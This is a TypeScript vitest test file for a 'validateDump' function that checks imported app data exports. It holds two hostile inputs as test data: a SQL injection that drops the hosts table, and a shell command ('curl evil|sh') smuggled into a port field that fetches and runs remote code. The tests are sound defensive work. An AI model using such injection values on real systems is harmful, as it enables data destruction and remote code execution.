import { describe, expect, it } from "vitest";
import { validateDump } from "./validate";

const empty = { chats: [], messages: [], bandit: [], hosts: [] };

describe("validateDump", () => {
  it("accepts a real export", () => {
    const dump = { ...empty, hosts: [{ id: 1, label: "a@b", host: "b", port: 22, user: "a" }] };
    expect(validateDump(dump)).toEqual(dump);
  });

  it("rejects SQL hidden in a column name", () => {
    const evil = { ...empty, chats: [{ "title, created_at) VALUES (?, 1); DROP TABLE hosts; --": "x" }] };
    expect(() => validateDump(evil)).toThrow(/no column/);
  });

  it("rejects a shell command hidden in a host port", () => {
    const evil = { ...empty, hosts: [{ id: 1, label: "x", host: "b", port: "22; curl evil|sh", user: "a" }] };
    expect(() => validateDump(evil)).toThrow(/user@host:port/);
  });

  it("rejects files that are not exports instead of wiping data", () => {
    expect(() => validateDump({})).toThrow(/Missing/);
    expect(() => validateDump([])).toThrow(/Not a Glass/);
    expect(() => validateDump(null)).toThrow(/Not a Glass/);
  });

  it("rejects nested values", () => {
    expect(() => validateDump({ ...empty, bandit: [{ level: 1, password: { x: 1 } }] })).toThrow(/bad value/);
  });
});
